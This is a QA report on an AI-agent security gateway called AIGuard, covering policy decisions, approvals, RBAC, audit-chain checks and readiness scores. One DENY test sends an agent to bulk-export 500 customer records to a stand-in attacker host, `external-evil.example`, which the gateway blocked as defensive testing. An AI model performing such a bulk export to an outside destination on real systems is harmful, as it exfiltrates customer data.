# AIGuard — Live Manual QA & End-to-End Test Report

**Date:** 21 December 2026 (IST)  
**Tester:** Manual browser operation (real Chromium, real clicks/forms), not code inspection alone  
**Frontend:** https://aiguard-web-gw5v.onrender.com/app  
**Backend:** https://aiguard-api-6f3i.onrender.com/  
**Account used:** documented demo `Security Admin` — `admin@aiguard.demo` (role checks also done with the documented `GRC Analyst` and `Human Approver` demo accounts)  
**Evidence folder:** `C:\Users\darak\Downloads\tridenthackathon\qa_evidence\` (30 screenshots, `00-` … `30-`)

> Safety: all actions used the platform's own synthetic/sandbox handlers. **No real customer data, no real money transfer, no real email, no real export, no production credentials or security settings were changed.** No application source code was modified.

---

## 1. Baseline vs final state

| Metric | Baseline (11:12) | Final (11:35) | Change |
|---|---|---|---|
| Gateway status | Operational / Gateway active, Live | Operational / Gateway active, Live | unchanged |
| Active agents | 6 | 6 | unchanged |
| Enforcing policies | 11 | 11 | unchanged |
| Audit events | 2,506 | 2,550 | +44 |
| Actions checked | 952 | 972 | +20 |
| Allowed / Blocked | 468 / 317 | 473 / 327 | +5 / +10 |
| Pending approvals | 1 | 0 | 1 cleared by another actor, 4 created/decided by this test, test-lab approval rejected in cleanup |

Screenshots: `01-dashboard-baseline.png`, final dashboard observed live at 11:35.

---

## 2. Critical capability finding (read this first)

The requested demo data (Aarav Mehta / CUST-QA-1001, Kavya Sharma / CUST-QA-1002, ₹1,000 transaction TXN-QA-1001) **cannot be represented by this deployment**:

* The live Tool Registry contains `get_customer_details`, `search_customer`, `get_ticket`, `send_email`, `export_customers`, `export_customer_records`, `read_external_document`, `update_credit_limit`, `delete_user`, real GitHub tools, and a few disabled QA tools. **There is no customer-creation tool and no transfer / transaction / payment / banking tool** (verified in the live UI and in the registered tool source).
* The Integration Overview explicitly states the synthetic CRM contains **"Two fake customer records and one fake ticket"**. `get_customer_details` returns a fixed fixture: `Acme (synthetic)`, APAC, enterprise, credit limit 25000. It does not store or return Aarav Mehta.
* `send_email` is explicitly an **email simulator**: "records only; never sends"; handler returns `sent: false`.

Therefore:
* No CUST-QA-1001 / CUST-QA-1002 records were created (no supported tool, and inventing one would be fabrication).
* The ₹1,000 transfer was **NOT TESTED as a transaction**. No money moved and no transfer handler exists. The platform's documented synthetic `send_email` approval flow was used to test the approval mechanism itself.
* I did not fabricate receipts, screenshots, API responses, or successful transactions.

---

## 3. Detailed QA table

Statuses: PASS / PARTIAL / FAIL / NOT TESTED.

| Feature | Test performed | Expected | Actual | Status |
|---|---|---|---|---|
| Dashboard | Logged in, recorded all counters, Live badge, recent decisions | Counters load and match backend | Gateway active; 6 agents; 11 policies; 2,506 audit events; 1 pending; 952 actions; Live badge. Final: 2,550 audit events, 0 pending. | **PASS** |
| AI Agent Runs | Submitted customer lookup, exact ₹1,000 transaction prompt, and public GitHub repo task | Live planner, governed tool calls, receipts, final answer | GitHub task fully worked. Customer lookup worked at gateway level but returned `Acme (synthetic)`. Transaction prompt failed after 107.8 s with planner JSON error and sandbox fallback; 0 steps. | **PARTIAL** |
| Security Gateway ALLOW | Ran `get_customer_details` with `customer_id: CUST-QA-1001` via live run | ALLOW, one execution, correct customer | **ALLOW**, `WITHIN_ASSIGNED_SCOPE`, receipt `exe-b7ff8fc5`, tool counter 4→5. Returned name `Acme (synthetic)`, not Aarav Mehta; the AI's own final answer says so. | **PARTIAL** |
| Security Gateway DENY | WorkspaceBot → `export_customers` with `scope=all`, `destination=external-evil.example`, count 500 | DENY, zero execution | **DENY**, `EXTERNAL_EXPORT_PROHIBITED`, `pol-external-export` v1, request `req-9da72cdf`, counter stayed 0. | **PASS** |
| REQUIRE_APPROVAL | WorkspaceBot → `send_email` to `external-review@example.test` as documented synthetic approval scenario | Pause before execution, approval created | **REQUIRE_APPROVAL**, `EXTERNAL_EMAIL_APPROVAL`, `pol-external-email` v1, `req-fb9e35b3`, approval `apr-b7ae5ac9`, counter stayed 2. ₹1,000 transaction scenario: **NOT TESTED** (no transaction tool). | **PARTIAL** |
| Approval execution | Reviewed exact args/hash, approved with reason | Consumed, executed once, audited | `apr-b7ae5ac9` consumed; decision history shows reviewer + reason; `send_email` counter 2→3 (exactly one); request status `succeeded`; audit `approval.approved` + `tool.executed` for `req-fb9e35b3`. | **PASS** |
| Approval rejection | Created second `send_email` approval `req-b128299f`, rejected with reason | Rejected, never executed | `apr-078078bc` rejected; request status `denied`; counter remained 3; audit `approval.rejected` + `gateway.decision` recorded. | **PASS** |
| Replay protection | Security Test Lab `sc-replay` | REPLAY_REJECTED, no double execution | **PASS**, observed `REPLAY_REJECTED`, first execution +1, replay itself added nothing. UI has no replay button; test lab exercised the real endpoint. | **PASS** |
| Argument tampering | Looked for a UI/isolated tamper control; inspected bind hash | Changed args invalidate approval | Approval hash `215c824b…` displayed and "Bound to arguments" documented; backend regression tests exist, but **no UI control to actually tamper args was available**. | **NOT TESTED** |
| Policies | Inspected /app/policies; verified precedence and six cases via gateway/lab | 11 active, fail-closed, six cases | 5 core + 6 custom active; precedence displayed; unassigned tool, disabled agent, unknown tool, invalid args, bulk export, finance approval all denied/paused as expected. No temp policy created (avoided changing production rules). | **PASS** |
| Tools | Inspected registry, schemas, counters, adapters, assigned agents; ran real GitHub read | Real schemas, counters, real handler | 18 tools visible; `github_repo_info` executed with verified receipt `exe-d0d55abb` and live GitHub data (1,556 stars, 87 issues). No transaction tool. | **PASS** |
| Agent Registry | Inspected 9 agents, 6 active, 28 grants, statuses | Least privilege, disable takes effect | Grants visible per agent; `LegacyBot` disabled and denied by lab; `QA-Customer-Reader` already existed (disabled) so no new agent created. Minor bug: "Most allowed" card shows `0` while ranking shows 17. | **PARTIAL** |
| Agent Workspace | New session: customer prompt + follow-up "What was the customer's ID?" | Persistent context, tool result, gateway decision | First message: live model, `get_customer_details` ALLOW, `req-2d43306c`, returned `Acme (synthetic)`. Follow-up failed: model proposed tool `none`, gateway DENY `req-d17eb484`, answer "no customer ID provided". | **PARTIAL** |
| AI Providers | Inspected /app/providers without changing active provider | Honest health states | `openrouter/openrouter/free` ACTIVE, connected_tested, 48 requests / 69,427 tokens / cost 0; `ollama` Service unavailable (HTTP 502); `gemini` connected_tested but 0 tenant requests; FREE_ONLY_MODE on; sandbox labelled as planner fallback. | **PASS** |
| Integration Centre | Inspected /app/connectors | No false "connected" claims | GitHub `connected_tested`; Google Workspace, Slack, MCP disconnected. Slack copy conflicts with the Providers page, which says "NOT IMPLEMENTED: no Slack adapter exists". | **PARTIAL** |
| Integration Overview | Inspected /app/integrations with Re-check | Honest installed/configured state | Native evaluator enforcing 11/11; SSE ready; audit chain valid; LangGraph unavailable (`No module named langchain_core`); OPA and AGT not installed; synthetic CRM/email/export labelled. | **PASS** |
| Audit Logs | Searched all test requests, ran Verify chain, exported JSON and CSV | Events recorded, chain valid, exports work | `gateway.decision`/`tool.executed`/`approval.approved`/`approval.rejected` found for `req-9da72cdf`, `req-fb9e35b3`, `req-b128299f`, `req-2d43306c`, `req-d17eb484`. Verify chain: **2,520 events verified**. JSON + CSV exports both succeeded and were themselves audited. | **PASS** |
| Security Test Lab | Clicked "Run all scenarios" | 13/13, no fake passes | `run-b00c1407`: **13/13 PASS in 5,724 ms**; DENY scenarios had 0 invocation delta; replay observed `REPLAY_REJECTED`; expiry `APPROVAL_EXPIRED`; tamper `TAMPER_DETECTED`. | **PASS** |
| Reports | Refreshed, compared with audit, exported JSON | Totals match recorded events | After refresh: 972 evaluated, 473 allowed, 327 blocked, 172 approvals; matches dashboard. Initial load transiently showed wrong cards (4 / 2 / 61 / 32) — loading-state bug. JSON bundle downloaded. | **PARTIAL** |
| Users & Roles | Inspected roles; logged in as Approver and Analyst; direct backend calls | Server-side RBAC, not just hidden buttons | 4 users; 3 documented roles. Approver UI hides execute; backend `POST /gateway/execute` → **403** (`cor-dd5b8a02`). Analyst `execute` → **403** (`cor-e699dbef`), `evaluate` → **200 ALLOW**, `GET /users` → **403** (`cor-ed58c85a`). | **PASS** |
| Settings | Inspected profile, capabilities, appearance, system health | Inspect only, no secrets | HttpOnly session, server capabilities, light/dark toggle (browser-local), API/DB/Policy/Gateway healthy. No secrets shown; no changes made. | **PASS** |

---

## 4. Evidence index (selected)

| File | What it proves |
|---|---|
| `00-login-page.png` | Documented demo login options |
| `01-dashboard-baseline.png` | Baseline counters and Live status |
| `02-tools-registry.png`, `03-tool-detail-get_customer_details.png` | Tool registry, 4 invocations, synthetic adapter, `customer_id` schema |
| `05-allow-prompt-entered.png`, `06-allow-run-result.png` | ALLOW run, receipt `exe-b7ff8fc5`, `Acme (synthetic)` result |
| `07-deny-request-ready.png`, `08-deny-gateway-result.png` | DENY with `req-9da72cdf`, counter 0 |
| `09-transaction-prompt-stuck.png`, `23-transaction-run-failed.png` | ₹1,000 prompt: 107.8 s, planner JSON error, sandbox fallback, 0 steps |
| `10-require-approval.png`, `11-approval-pending-details.png` | REQUIRE_APPROVAL, exact args, hash, expiry |
| `12-approval-approved.png`, `13-approved-request-detail.png` | Approval consumed, counter 2→3 |
| `14-approval-rejected.png` | Rejection recorded, counter unchanged |
| `15-policies.png`, `16-agent-registry.png` | Policies and agent grants |
| `17-workspace-session.png`, `18-workspace-followup-fail.png` | Workspace ALLOW then context failure with tool `none` |
| `19-providers.png`, `20-integration-centre.png`, `21-integration-overview.png` | Provider/integration honesty |
| `22-github-live-run.png` | Real GitHub REST call, receipt `exe-d0d55abb` |
| `24-audit-chain-verified.png`, `25-audit-events-list.png` | Chain valid 2,520, test events present |
| `26-test-lab-13-13.png` | 13/13 lab results |
| `27-reports.png`, `28-users-roles.png`, `29-approver-restricted-gateway.png`, `30-settings.png` | Reports, roles, RBAC, settings |

---

## 5. Final evaluation — honest verdict

1. **Does the whole website work?** Mostly yes. All 16 menu sections load and function; the core gateway, approvals, audit and test lab genuinely work. Two demonstrable failures: the ₹1,000-style free-form prompt fails planning, and workspace follow-up context is not retained.
2. **Does ALLOW execute an authorized operation?** Yes — real tool call, receipt, counter +1.
3. **Does DENY genuinely prevent execution?** Yes — counter stayed 0, with request ID and policy recorded.
4. **Does REQUIRE_APPROVAL genuinely pause execution?** Yes — verified with the synthetic email simulator; tool not invoked until approval.
5. **Does approval execute the exact approved action only once?** Yes — exact stored args/hash, counter +1 only, replay rejected by the lab.
6. **Does rejection prevent execution?** Yes — counter unchanged.
7. **Does the ₹1,000 simulated transaction work if a suitable synthetic tool exists?** **No suitable tool exists**, so it was not tested. The AI run failed before any tool call. No money moved.
8. **Do audit records accurately reflect operations?** Yes — events found for every test request, chain verified over 2,520 events.
9. **Does the Security Test Lab work?** Yes — 13/13 with invocation-delta evidence.
10. **Do all 16 menu sections work?** Yes; all 16 exist and render. Quality varies (see Reports and Slack copy issues).
11. **Real implementations:** deterministic gateway, policy evaluator, RBAC + backend 403s, approval single-use/hash/TTL, SHA-256 audit chain, SSE stream, PostgreSQL persistence, live OpenRouter planning, live GitHub REST tools, exports, test lab.
12. **Simulated:** CRM customer reads (fixed Acme/Beta fixture), email simulator, export simulator, finance credit-limit fixture, prompt-injection document, sandbox planner fallback.
13. **Broken / incomplete:** no customer-creation tool, no transaction tool, free-form financial prompt fails planner (invalid JSON), workspace follow-up loses context and proposes tool `none`, Reports summary cards show stale wrong values on first load, "Most allowed" card shows 0, Slack description inconsistent between two pages, LangGraph/OPA/AGT/MCP server not actually available.
14. **Fix before hackathon judging:** (a) add a clearly-labelled synthetic transfer tool with `TXN-QA-*` support, or stop advertising a ₹1,000 approval demo; (b) seed editable synthetic customers including Aarav Mehta/Kavya Sharma, or change the demo script to Acme; (c) fix planner JSON robustness and workspace context; (d) fix Reports initial counters and "Most allowed" card; (e) align Slack copy across pages; (f) reject test-lab approvals automatically in cleanup or expose a one-click cleanup.

### Scores (out of 100)

| Category | Score | Rationale |
|---|---|---|
| Frontend functionality | 82 | All pages work; minor stale-card/ranking inconsistencies |
| Backend functionality | 90 | Stable API, persistence, honest health; planner JSON failure |
| AI agent execution | 65 | GitHub/live planning works; complex prompt failed; no context retention |
| Gateway enforcement | 96 | ALLOW/DENY/APPROVAL all evidenced with counters and receipts |
| Approval workflow | 92 | Consume-once, hash, TTL, reject, replay/expiry proven; no real transaction capability |
| Audit integrity | 95 | Chain verified, events correlate, exports audited |
| Integration functionality | 70 | GitHub real; most connectors disconnected; frameworks absent |
| Role-based permissions | 95 | UI + real 403s verified for two restricted roles |
| Security testing | 96 | 13/13 with invocation deltas, no manual pass-marking |
| **Overall readiness** | **78** | Strong hackathon demo; the three requested headline scenarios cannot all be demonstrated as specified |

---

## 6. Cleanup performed

* Rejected the test-lab-created synthetic approval `apr-8ea01ba9` / `req-7bdeb96c` with an audit reason; review queue is now **0 open requests**.
* No temporary agent, policy, customer, or real transaction was created by this audit, so nothing else needed removal.
* Pre-existing QA artefacts from earlier sessions were left untouched (they were already disabled): agents `AIGUARD-QA-Bot`, `QA-Customer-Reader`; tools `aiguard_qa_tool`, `aiguard_qa_smoke_tool`, `get_methods_process`; active custom policy `AIGUARD-QA-Policy` v7. Flagged here rather than deleted because they predate this audit and may be evaluation fixtures.
* Historical audit events were deliberately preserved as evidence. No real email, export, payment, or credential change occurred.
